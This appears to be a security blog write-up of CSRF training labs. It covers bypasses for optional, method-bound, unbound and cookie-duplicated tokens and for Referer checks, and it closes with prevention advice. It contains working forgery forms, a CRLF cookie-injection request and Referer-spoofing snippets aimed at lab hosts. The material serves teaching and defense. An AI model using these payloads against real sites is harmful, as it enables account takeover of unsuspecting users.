---
title: "CSRF: Bypassing Defenses and Chaining Impact"
description: "Why CSRF tokens fail when they are optional, method-bound, or detached from the session, and how to chain the resulting forgeries."
category: "web-application"
date: 2026-02-25
tags: ["csrf", "session", "same-site"]
featured: false
draft: false
---

Cross-site request forgery abuses a browser property: cookies attach to requests based on destination, not initiator. If a state-changing endpoint authenticates only with a session cookie and accepts any origin, an attacker's page can perform that action as the logged-in victim. The labs here start with no protection at all, then weaken each defense developers commonly add — optional or method-bound tokens, tokens unbound to the session, and Referer checks — until nothing remains.

## Overview

An attack needs a relevant action, cookie-based authentication, and no unpredictable parameter the attacker cannot determine. Defenses break one condition: synchronizer tokens add a secret tied to the session, `SameSite` reduces cross-site attachment, and `Origin`/`Referer` checks validate the source. Each is sound only if enforced completely; a token checked for `POST` but not `GET`, or validated against a cookie the attacker can overwrite, protects nothing.

## How it works

### The basic forgery

The classic proof is an HTML form that targets the endpoint and self-submits on load. No response needs to be read; the side effect happens server-side.

### Token validation gaps

Developers frequently implement token checks with conditional logic that can be avoided:

- **Method-dependent validation:** the token is verified for `POST`, but the handler also accepts `GET`, which skips the check.
- **Presence-dependent validation:** a missing token skips the check entirely, so omitting it wins.
- **Not tied to the session:** a token from the attacker's own account is accepted.
- **Tied to a non-session cookie:** the token is compared with a cookie such as `csrfKey`, which can be injected separately.
- **Duplicated in a cookie:** body and cookie are compared, so setting both to the same attacker-chosen value passes.

### Referer and SameSite

Referer validation fails in familiar ways. If an absent header is acceptable, `no-referrer` suppresses it. If the check merely searches for the site's domain anywhere in the header, a query string satisfies it; browsers strip query strings by default, but `Referrer-Policy: unsafe-url` restores them. `SameSite` works when set to `Lax` or `Strict`, though many deployments leave it unset.

## Walkthrough highlights

With no defenses, Burp's CSRF PoC generator produces the whole attack. A hand-written equivalent is small enough to host anywhere:

```html
<form method="POST" action="https://LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="attacker@example.com">
</form>
<script>
  document.forms[0].submit();
</script>
```

When validation depends on the method, convert the form to `GET`; the endpoint processes the change without checking the token.

When validation depends on the token being present, the exploit simply omits it:

```html
<form method="POST" action="https://LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="attacker@example.com">
</form>
```

When the token is unbound to the session, the attacker copies a fresh token from their own account into the PoC; if tokens are single-use, generate it immediately before delivery.

The non-session-cookie variant is more interesting. The search feature reflects input into a `Set-Cookie` header, allowing cookie injection through the URL:

```http
GET /?search=test%0d%0aSet-Cookie:%20csrfKey=$CSRF_KEY HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

The exploit then loads that URL in an image and submits the form when the image fails to load, ensuring the cookie is set first:

```html
<form method="POST" action="https://LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="$TOKEN">
</form>
<img src="https://LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=$CSRF_KEY" onerror="document.forms[0].submit()">
```

If the token is duplicated in a cookie, set both the injected cookie and the body parameter to `fake`; no victim token is needed.

Referer-based checks are bypassed by suppressing the header:

```html
<meta name="referrer" content="no-referrer">
```

When the header must be present, `history.pushState` can put the target domain in a query string, with full referrer propagation restored:

```html
<meta name="referrer" content="unsafe-url">
<script>
  history.pushState("", "", "/?LAB-ID.web-security-academy.net");
</script>
```

The resulting `Referer` is the attacker's origin with the target domain appended as a query parameter, which passes a substring check.

## Chaining impact

Email change is canonical because it enables full takeover: change the address, trigger a reset, receive the token. Other targets include password changes without the current password, disabling MFA, creating API keys, and altering permissions. CSRF also chains with XSS, since script in the origin can read the anti-CSRF token; self-XSS and clickjacking are related variants with more social engineering but the same trust failure.

## Detection and prevention

- Issue a per-session, unpredictable synchronizer token and validate it on every state-changing request, including `GET` handlers that should not exist in the first place.
- Bind tokens to the authenticated session and reject requests with missing or malformed tokens rather than skipping the check.
- Set session cookies to `SameSite=Lax` or `Strict`, plus `Secure` and `HttpOnly`.
- Validate `Origin` (and `Referer` as a fallback) against an allowlist, but treat this as defense in depth.
- Never compare a body token with a cookie token alone; an attacker who can set cookies controls both sides.
- Re-authenticate or require a second factor for sensitive operations such as email and password changes.
- Avoid reflecting request data into response headers, which is what makes cookie injection possible.

## Key takeaways

- A CSRF defense is only as strong as its weakest conditional: missing tokens, alternate methods, and unbound values all break it.
- Cookie injection and Referer parsing quirks turn "almost correct" validation into a full bypass.
- The impact of CSRF is the impact of the forged action; email change is usually a direct path to account takeover.
- `SameSite` and token checks are complementary. Neither one alone covers every browser and deployment edge case.
